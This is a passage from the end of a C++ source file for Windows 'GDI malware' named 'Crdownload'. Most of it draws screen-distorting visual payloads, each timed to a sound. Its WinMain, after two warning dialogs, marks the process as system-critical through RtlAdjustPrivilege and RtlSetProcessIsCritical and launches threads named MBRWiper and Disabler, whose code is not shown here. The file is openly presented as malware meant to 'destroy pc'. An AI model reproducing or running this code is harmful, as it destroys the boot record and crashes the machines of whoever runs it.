    int sh = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        HDC hdc = GetDC(NULL);
        SetStretchBltMode(hdc, COLORONCOLOR);
        int mode = rand() % 3;
        if (mode == 0) {
            StretchBlt(hdc, -24, -24, sw + 48, sh + 48, hdc, 0, 0, sw, sh, SRCCOPY);
        }
        else if (mode == 1) {
            StretchBlt(hdc, 24, 24, sw - 48, sh - 48, hdc, 0, 0, sw, sh, SRCCOPY);
        }
        for (int i = 0; i < 65; ++i) {
            int sx = (rand() % (sw / 32)) * 32;
            int sy = (rand() % (sh / 32)) * 32;
            int dx = sx + ((rand() % 3) - 1) * 32;
            int dy = sy + ((rand() % 3) - 1) * 32;
            DWORD rop = (rand() % 3 == 0) ? SRCAND : ((rand() & 1) ? SRCPAINT : SRCINVERT);
            BitBlt(hdc, dx, dy, 32, 32, hdc, sx, sy, rop);
        }
        ReleaseDC(NULL, hdc);
        Sleep(10);
    }
    return 0;
}
DWORD WINAPI payload8(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    BITMAPINFO bmi;
    ZeroMemory(&bmi, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = sw;
    bmi.bmiHeader.biHeight = -sh;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    int offset = 0;
    while (1) {
        HDC hdc = GetDC(NULL);
        HDC memDc = CreateCompatibleDC(hdc);
        DWORD* bits = NULL;
        HBITMAP hBmp = CreateDIBSection(memDc, &bmi, DIB_RGB_COLORS, (void**)&bits, NULL, 0);
        if (hBmp && bits) {
            HGDIOBJ oldBmp = SelectObject(memDc, hBmp);
            for (int y = 0; y < sh; ++y) {
                int pos = (y + offset) % sh;
                unsigned char g = (unsigned char)(255 - (pos * 255) / sh);
                DWORD color = ((DWORD)g << 8);
                DWORD* row = bits + y * sw;
                for (int x = 0; x < sw; ++x) {
                    row[x] = color;
                }
            }
            BitBlt(hdc, 0, 0, sw, sh, memDc, 0, 0, SRCCOPY);
            SelectObject(memDc, oldBmp);
            DeleteObject(hBmp);
        }
        DeleteDC(memDc);
        ReleaseDC(NULL, hdc);

        offset += 8;
        if (offset >= sh) offset -= sh;
        Sleep(15);
    }
    return 0;
}
namespace Colors {
    DWORD HslToRgb(double h, double s, double l) {
        double c = (1.0 - fabs(2.0 * l - 1.0)) * s;
        double hh = fmod(h, 360.0) / 60.0;
        double x = c * (1.0 - fabs(fmod(hh, 2.0) - 1.0));
        double r = 0.0, g = 0.0, b = 0.0;

        if (hh >= 0.0 && hh < 1.0) { r = c; g = x; b = 0.0; }
        else if (hh >= 1.0 && hh < 2.0) { r = x; g = c; b = 0.0; }
        else if (hh >= 2.0 && hh < 3.0) { r = 0.0; g = c; b = x; }
        else if (hh >= 3.0 && hh < 4.0) { r = 0.0; g = x; b = c; }
        else if (hh >= 4.0 && hh < 5.0) { r = x; g = 0.0; b = c; }
        else if (hh >= 5.0 && hh < 6.0) { r = c; g = 0.0; b = x; }

        double m = l - c * 0.5;
        unsigned char R = (unsigned char)((r + m) * 255.0);
        unsigned char G = (unsigned char)((g + m) * 255.0);
        unsigned char B = (unsigned char)((b + m) * 255.0);
        return ((DWORD)R << 16) | ((DWORD)G << 8) | (DWORD)B;
    }
}

DWORD WINAPI payload9(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    BITMAPINFO bmi;
    ZeroMemory(&bmi, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = sw;
    bmi.bmiHeader.biHeight = -sh;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    double phase = 0.0;
    while (1) {
        HDC hdc = GetDC(NULL);
        HDC memDc = CreateCompatibleDC(hdc);
        DWORD* bits = NULL;
        HBITMAP hBmp = CreateDIBSection(memDc, &bmi, DIB_RGB_COLORS, (void**)&bits, NULL, 0);
        if (hBmp && bits) {
            HGDIOBJ oldBmp = SelectObject(memDc, hBmp);
            for (int y = 0; y < sh; ++y) {
                double wave = sin((double)y * 0.02 + phase);
                double l = 0.45 + 0.30 * wave;
                DWORD col = Colors::HslToRgb(120.0, 1.0, l);
                DWORD* row = bits + y * sw;
                for (int x = 0; x < sw; ++x) {
                    row[x] = col;
                }
            }
            BitBlt(hdc, 0, 0, sw, sh, memDc, 0, 0, SRCCOPY);
            SelectObject(memDc, oldBmp);
            DeleteObject(hBmp);
        }
        DeleteDC(memDc);
        ReleaseDC(NULL, hdc);

        phase += 0.12;
        Sleep(15);
    }
    return 0;
}
DWORD WINAPI payload10(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        HDC hdc = GetDC(NULL);
        HBRUSH blueBrush = CreateSolidBrush(RGB(0, 0, 255));
        RECT rc = { 0, 0, sw, sh };
        FillRect(hdc, &rc, blueBrush);
        DeleteObject(blueBrush);

        for (int i = 0; i < 15; ++i) {
            POINT* pts = (POINT*)HeapAlloc(GetProcessHeap(), 0, sizeof(POINT) * 3);
            if (pts) {
                pts[0].x = rand() % sw;
                pts[0].y = rand() % sh;
                pts[1].x = rand() % sw;
                pts[1].y = rand() % sh;
                pts[2].x = rand() % sw;
                pts[2].y = rand() % sh;

                HBRUSH triBrush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
                HPEN triPen = CreatePen(PS_SOLID, 1, RGB(255, 255, 255));
                HGDIOBJ oldBrush = SelectObject(hdc, triBrush);
                HGDIOBJ oldPen = SelectObject(hdc, triPen);

                Polygon(hdc, pts, 3);

                SelectObject(hdc, oldBrush);
                SelectObject(hdc, oldPen);
                DeleteObject(triBrush);
                DeleteObject(triPen);
                HeapFree(GetProcessHeap(), 0, pts);
            }
        }

        ReleaseDC(NULL, hdc);
        Sleep(20);
    }
    return 0;
}
struct HSL {
    float h;
    float s;
    float l;
};

namespace Colors {
    HSL rgb2hsl(RGBQUAD rgb) {
        HSL hsl;
        float r = rgb.rgbRed / 255.0f;
        float g = rgb.rgbGreen / 255.0f;
        float b = rgb.rgbBlue / 255.0f;
        float maxVal = (r > g) ? ((r > b) ? r : b) : ((g > b) ? g : b);
        float minVal = (r < g) ? ((r < b) ? r : b) : ((g < b) ? g : b);
        hsl.h = hsl.s = hsl.l = (maxVal + minVal) / 2.0f;
        if (maxVal == minVal) {
            hsl.h = hsl.s = 0.0f;
        }
        else {
            float d = maxVal - minVal;
            hsl.s = (hsl.l > 0.5f) ? d / (2.0f - maxVal - minVal) : d / (maxVal + minVal);
            if (maxVal == r) hsl.h = (g - b) / d + (g < b ? 6.0f : 0.0f);
            else if (maxVal == g) hsl.h = (b - r) / d + 2.0f;
            else hsl.h = (r - g) / d + 4.0f;
            hsl.h /= 6.0f;
        }
        return hsl;
    }

    float hue2rgb(float p, float q, float t) {
        if (t < 0.0f) t += 1.0f;
        if (t > 1.0f) t -= 1.0f;
        if (t < 1.0f / 6.0f) return p + (q - p) * 6.0f * t;
        if (t < 1.0f / 2.0f) return q;
        if (t < 2.0f / 3.0f) return p + (q - p) * (2.0f / 3.0f - t) * 6.0f;
        return p;
    }

    RGBQUAD hsl2rgb(HSL hsl) {
        RGBQUAD rgb;
        rgb.rgbReserved = 0;
        float r, g, b;
        if (hsl.s == 0.0f) {
            r = g = b = hsl.l;
        }
        else {
            float q = (hsl.l < 0.5f) ? (hsl.l * (1.0f + hsl.s)) : (hsl.l + hsl.s - hsl.l * hsl.s);
            float p = 2.0f * hsl.l - q;
            r = hue2rgb(p, q, hsl.h + 1.0f / 3.0f);
            g = hue2rgb(p, q, hsl.h);
            b = hue2rgb(p, q, hsl.h - 1.0f / 3.0f);
        }
        rgb.rgbRed = (BYTE)(r * 255.0f);
        rgb.rgbGreen = (BYTE)(g * 255.0f);
        rgb.rgbBlue = (BYTE)(b * 255.0f);
        return rgb;
    }
}

DWORD WINAPI payload11(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hdcCopy = CreateCompatibleDC(hdc);
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    BITMAPINFO bmpi = { 0 };
    HBITMAP bmp;

    bmpi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmpi.bmiHeader.biWidth = screenWidth;
    bmpi.bmiHeader.biHeight = screenHeight;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;

    RGBQUAD* rgbquad = NULL;
    HSL hslcolor;

    bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);
    ReleaseDC(NULL, hdc);

    INT i = 0;
    int sx = 12;
    int sy = 12;

    while (1) {
        hdc = GetDC(NULL);

        BitBlt(hdcCopy, sx, 0, screenWidth - sx, screenHeight - sy, hdc, 0, sy, SRCCOPY);
        BitBlt(hdcCopy, 0, 0, sx, screenHeight - sy, hdc, screenWidth - sx, sy, SRCCOPY);
        BitBlt(hdcCopy, sx, screenHeight - sy, screenWidth - sx, sy, hdc, 0, 0, SRCCOPY);
        BitBlt(hdcCopy, 0, screenHeight - sy, sx, sy, hdc, screenWidth - sx, 0, SRCCOPY);

        RGBQUAD rgbquadCopy;

        for (int x = 0; x < screenWidth; x++) {
            for (int y = 0; y < screenHeight; y++) {
                int index = y * screenWidth + x;
                int fx = (int)((i ^ 4) + (i * 4) * cbrt(x / 20.0));
                rgbquadCopy = rgbquad[index];
                hslcolor = Colors::rgb2hsl(rgbquadCopy);
                hslcolor.h = fmod(fx / 400.0f + (float)y / screenHeight * 0.2f, 1.0f);
                rgbquad[index] = Colors::hsl2rgb(hslcolor);
            }
        }

        i++;

        StretchBlt(hdc, 0, 0, screenWidth, screenHeight, hdcCopy, 0, 0, screenWidth, screenHeight, NOTSRCCOPY);
        ReleaseDC(NULL, hdc);
    }

    return 0x00;
}
DWORD WINAPI payload12(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hdcCopy = CreateCompatibleDC(hdc);
    int w = GetSystemMetrics(0);
    int h = GetSystemMetrics(1);
    BITMAPINFO bmpi = { 0 };
    HBITMAP bmp;

    bmpi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmpi.bmiHeader.biWidth = w;
    bmpi.bmiHeader.biHeight = h;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;

    RGBQUAD* rgbquad = NULL;
    HSL hslcolor;

    bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);
    ReleaseDC(NULL, hdc);

    INT i = 0;

    while (1)
    {
        hdc = GetDC(NULL);
        StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);

        RGBQUAD rgbquadCopy;

        for (int x = 0; x < w; x++)
        {
            for (int y = 0; y < h; y++)
            {
                int index = y * w + x;

                FLOAT fx = (FLOAT)((x ^ (x + y)) + (i * 4));

                rgbquadCopy = rgbquad[index];

                hslcolor = Colors::rgb2hsl(rgbquadCopy);
                hslcolor.h = fmod(fx / 300.f + (float)y / h * .1f, 1.f);

                rgbquad[index] = Colors::hsl2rgb(hslcolor);
            }
        }

        i++;
        StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, SRCCOPY);
        ReleaseDC(NULL, hdc);
    }

    return 0x00;
}
void DrawWireCube(HDC hdc, double cx, double cy, double size, double ax, double ay, double az, COLORREF col) {
    HPEN pen = CreatePen(PS_SOLID, 2, col);
    HGDIOBJ oldPen = SelectObject(hdc, pen);

    double cax = cos(ax), sax = sin(ax);
    double cay = cos(ay), say = sin(ay);
    double caz = cos(az), saz = sin(az);

    int* sx = (int*)HeapAlloc(GetProcessHeap(), 0, sizeof(int) * 8);
    int* sy = (int*)HeapAlloc(GetProcessHeap(), 0, sizeof(int) * 8);

    if (sx && sy) {
        for (int i = 0; i < 8; ++i) {
            double x = (i & 1) ? size : -size;
            double y = (i & 2) ? size : -size;
            double z = (i & 4) ? size : -size;

            double y1 = y * cax - z * sax;
            double z1 = y * sax + z * cax;

            double x2 = x * cay + z1 * say;
            double z2 = -x * say + z1 * cay;

            double x3 = x2 * caz - y1 * saz;
            double y3 = x2 * saz + y1 * caz;

            double fov = 400.0 / (400.0 + z2);
            sx[i] = (int)(cx + x3 * fov);
            sy[i] = (int)(cy + y3 * fov);
        }

        for (int i = 0; i < 8; ++i) {
            for (int bit = 1; bit <= 4; bit <<= 1) {
                if (!(i & bit)) {
                    int j = i | bit;
                    MoveToEx(hdc, sx[i], sy[i], NULL);
                    LineTo(hdc, sx[j], sy[j]);
                }
            }
        }
    }

    if (sx) HeapFree(GetProcessHeap(), 0, sx);
    if (sy) HeapFree(GetProcessHeap(), 0, sy);
    SelectObject(hdc, oldPen);
    DeleteObject(pen);
}

DWORD WINAPI payload14(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    double phase = 0.0;

    while (1) {
        HDC hdc = GetDC(NULL);
        HBRUSH brush = CreateSolidBrush(RGB(
            (int)(127.5 + 127.5 * sin(phase)),
            (int)(127.5 + 127.5 * sin(phase + 2.094)),
            (int)(127.5 + 127.5 * sin(phase + 4.188))
        ));
        HGDIOBJ oldBrush = SelectObject(hdc, brush);
        PatBlt(hdc, 0, 0, sw, sh, PATINVERT);
        SelectObject(hdc, oldBrush);
        DeleteObject(brush);
        ReleaseDC(NULL, hdc);

        phase += 0.06;
        Sleep(15);
    }
    return 0;
}

DWORD WINAPI cube(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    double cubeRadius = 90.0;
    double cx = sw * 0.5;
    double cy = sh * 0.5;
    double vx = 7.0;
    double vy = 6.0;
    double ax = 0.0, ay = 0.0, az = 0.0;
    double phase = 0.0;

    while (1) {
        HDC hdc = GetDC(NULL);
        COLORREF cubeCol = RGB(
            (int)(127.5 + 127.5 * sin(phase * 1.7)),
            (int)(127.5 + 127.5 * sin(phase * 1.7 + 2.094)),
            (int)(127.5 + 127.5 * sin(phase * 1.7 + 4.188))
        );

        DrawWireCube(hdc, cx, cy, cubeRadius, ax, ay, az, cubeCol);
        DrawWireCube(hdc, cx, cy, cubeRadius * 0.55, -ax * 1.5, -ay * 1.5, az * 1.5, cubeCol);
        DrawWireCube(hdc, cx, cy, cubeRadius * 0.25, ax * 2.2, ay * 2.2, -az * 2.2, cubeCol);
        ReleaseDC(NULL, hdc);

        cx += vx;
        cy += vy;
        if (cx - cubeRadius <= 0.0 || cx + cubeRadius >= (double)sw) {
            vx = -vx;
        }
        if (cy - cubeRadius <= 0.0 || cy + cubeRadius >= (double)sh) {
            vy = -vy;
        }

        ax += 0.05;
        ay += 0.04;
        az += 0.03;
        phase += 0.06;
        Sleep(15);
    }
    return 0;
}
typedef union _RGBQUAD {
    COLORREF rgb;
    struct {
        BYTE r;
        BYTE g;
        BYTE b;
        BYTE Reserved;
    };
}_RGBQUAD, * PRGBQUAD;
int red, green, blue;
bool ifcolorblue = false, ifblue = false;
COLORREF Hue(int length) { 
    if (red != length) {
        red < length; red++;
        if (ifblue == true) {
            return RGB(red, 0, length);
        }
        else {
            return RGB(red, 0, 0);
        }
    }
    else {
        if (green != length) {
            green < length; green++;
            return RGB(length, green, 0);
        }
        else {
            if (blue != length) {
                blue < length; blue++;
                return RGB(0, length, blue);
            }
            else {
                red = 0; green = 0; blue = 0;
                ifblue = true;
            }
        }
    }
}
DWORD WINAPI payload13(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
    INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    BITMAPINFO bmi = { 0 };
    PRGBQUAD rgbScreen = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = h;
    HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
    SelectObject(hdcMem, hbmTemp);
    for (;;) {
        hdcScreen = GetDC(0);
        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
        for (INT i = 0; i < w * h; i++) {
            INT x = i % w, y = i / w;
            rgbScreen[i].rgb += x ^ y;
        }
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
    }
}
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (MessageBoxA(NULL, "Hi! This program - malware", "Crdownload", MB_YESNO | MB_ICONWARNING) != IDYES) {
        return 0;
    }
    if (MessageBoxA(NULL, "Do you want to continiume, click yes - destroy pc, click no - exit. Continiume?", "Crdownload", MB_YESNO | MB_ICONWARNING) != IDYES) {
        return 0;
    }
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        BOOLEAN bl; RAPdef rPriv = (RAPdef)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
        RSPICdef fCrit = (RSPICdef)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");
        if (rPriv != NULL && fCrit != NULL) { rPriv(20, TRUE, FALSE, &bl); fCrit(TRUE, NULL, FALSE); }
    }
    CreateThread(0, 0, MBRWiper, 0, 0, 0);
    CreateThread(0, 0, Disabler, 0, 0, 0);
    Sleep(5000);
    srand((unsigned int)GetTickCount());

    GdiplusStartupInput gdiplusStartupInput;
    ULONG_PTR gdiplusToken = 0;
    GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    HANDLE h1 = CreateThread(NULL, 0, payload1, NULL, 0, NULL);
    HANDLE hZoom = CreateThread(NULL, 0, Zoom, NULL, 0, NULL);
    Sound1();
    if (h1) { TerminateThread(h1, 0); CloseHandle(h1); }
    if (hZoom) { TerminateThread(hZoom, 0); CloseHandle(hZoom); }

    HANDLE h2 = CreateThread(NULL, 0, payload2, NULL, 0, NULL);
    HANDLE hSines = CreateThread(NULL, 0, sines, NULL, 0, NULL);
    Sound2();
    if (h2) { TerminateThread(h2, 0); CloseHandle(h2); }
    if (hSines) { TerminateThread(hSines, 0); CloseHandle(hSines); }

    HANDLE h3 = CreateThread(NULL, 0, payload3, NULL, 0, NULL);
    Sound3();
    if (h3) { TerminateThread(h3, 0); CloseHandle(h3); }

    HANDLE h4 = CreateThread(NULL, 0, payload4, NULL, 0, NULL);
    Sound4();
    if (h4) { TerminateThread(h4, 0); CloseHandle(h4); }

    HANDLE h5 = CreateThread(NULL, 0, payload5, NULL, 0, NULL);
    Sound5();
    if (h5) { TerminateThread(h5, 0); CloseHandle(h5); }

    HANDLE h6 = CreateThread(NULL, 0, payload6, NULL, 0, NULL);
    Sound6();
    if (h6) { TerminateThread(h6, 0); CloseHandle(h6); }

    HANDLE h7 = CreateThread(NULL, 0, payload7, NULL, 0, NULL);
    Sound7();
    if (h7) { TerminateThread(h7, 0); CloseHandle(h7); }

    HANDLE h8 = CreateThread(NULL, 0, payload8, NULL, 0, NULL);
    Sound8();
    if (h8) { TerminateThread(h8, 0); CloseHandle(h8); }

    HANDLE h9 = CreateThread(NULL, 0, payload9, NULL, 0, NULL);
    Sound9();
    if (h9) { TerminateThread(h9, 0); CloseHandle(h9); }

    HANDLE h10 = CreateThread(NULL, 0, payload10, NULL, 0, NULL);
    Sound10();
    if (h10) { TerminateThread(h10, 0); CloseHandle(h10); }

    HANDLE h11 = CreateThread(NULL, 0, payload11, NULL, 0, NULL);
    Sound11();
    if (h11) { TerminateThread(h11, 0); CloseHandle(h11); }

    HANDLE h12 = CreateThread(NULL, 0, payload12, NULL, 0, NULL);
    Sound12();
    if (h12) { TerminateThread(h12, 0); CloseHandle(h12); }

    HANDLE h13 = CreateThread(NULL, 0, payload13, NULL, 0, NULL);
    Sound13();
    if (h13) { TerminateThread(h13, 0); CloseHandle(h13); }

    HANDLE h14 = CreateThread(NULL, 0, payload14, NULL, 0, NULL);
    HANDLE hCube = CreateThread(NULL, 0, cube, NULL, 0, NULL);
    Sound14();
    if (h14) { TerminateThread(h14, 0); CloseHandle(h14); }
    if (hCube) { TerminateThread(hCube, 0); CloseHandle(hCube); }

    InvalidateRect(NULL, NULL, TRUE);
    GdiplusShutdown(gdiplusToken);
    ExitProcess(0);
    return 0;
}